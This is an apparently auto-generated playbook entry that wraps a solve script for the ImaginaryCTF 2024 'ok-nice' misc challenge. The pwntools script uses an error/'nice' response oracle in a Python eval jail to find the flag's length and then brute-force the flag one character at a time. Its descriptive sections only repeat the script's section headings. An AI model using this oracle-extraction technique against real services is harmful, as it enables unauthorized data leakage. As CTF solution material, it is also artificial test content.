# challenge

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-0ECD74FCDE7996C7`
> Repository: ImaginaryCTF/ImaginaryCTF-2024-Challenges
> Original path: Misc/ok-nice/challenge/solve.py
> Source: https://github.com/ImaginaryCTF/ImaginaryCTF-2024-Challenges/blob/21ea0e040638b953f5cc0efca1d900024899a7bc/Misc/ok-nice/challenge/solve.py
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** ImaginaryCTF 2024 Challenges
**Difficulty:** 

## Description

========================= Setup ========================= ========================= Find length of the flag ========================= ========================= Find the flag =========================

## Concept

========================= Setup ========================= ========================= Find length of the flag ========================= ========================= Find the flag =========================

## Objective

Use the documented challenge script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- challenge
- miscellaneous

## Tools

pwntools

## Phases

### analysis: Review the documented script

========================= Setup ========================= ========================= Find length of the flag ========================= ========================= Find the flag =========================

**Expected:** The script's inputs and assumptions match the target.

### exploitation: challenge

Run the documented challenge script with challenge-specific values.

```python
# ========================= Setup =========================
from pwn import *
io = remote("{target_ip}", 1337)
def read():
	(io.readuntil(b'input: '))

read()

# ========================= Find length of the flag =========================

flag_len=0
for i in range(5,100):
	io.sendline(f'ord(flag[{("True+"*i)[:-1]}])'.encode())
	x=io.readline().strip()
	if b'nice' in x:
		continue
	if b'error' in x:
		flag_len=i-1
		print(f'Found len! len={flag_len}')
		break

# ========================= Find the flag =========================
flag='i' # for flag[0] we would have to use False instead of True but we already know the first character.
for i in range(1,flag_len):
	for j in range(30,130):	
		payload=f'[{("True,"*j)[:-1]}][ord(flag[{("True+"*i)[:-1]}])]'
		io.sendline(payload.encode())
		x = io.readline().strip()
		if b'error' in x:
			continue
		if b'nice' in x:
			flag += chr(j-1)
			break

print(flag)
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `ImaginaryCTF/ImaginaryCTF-2024-Challenges`
- Path: `Misc/ok-nice/challenge/solve.py`
- Commit: `21ea0e040638b953f5cc0efca1d900024899a7bc`
- URL: https://github.com/ImaginaryCTF/ImaginaryCTF-2024-Challenges/blob/21ea0e040638b953f5cc0efca1d900024899a7bc/Misc/ok-nice/challenge/solve.py

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
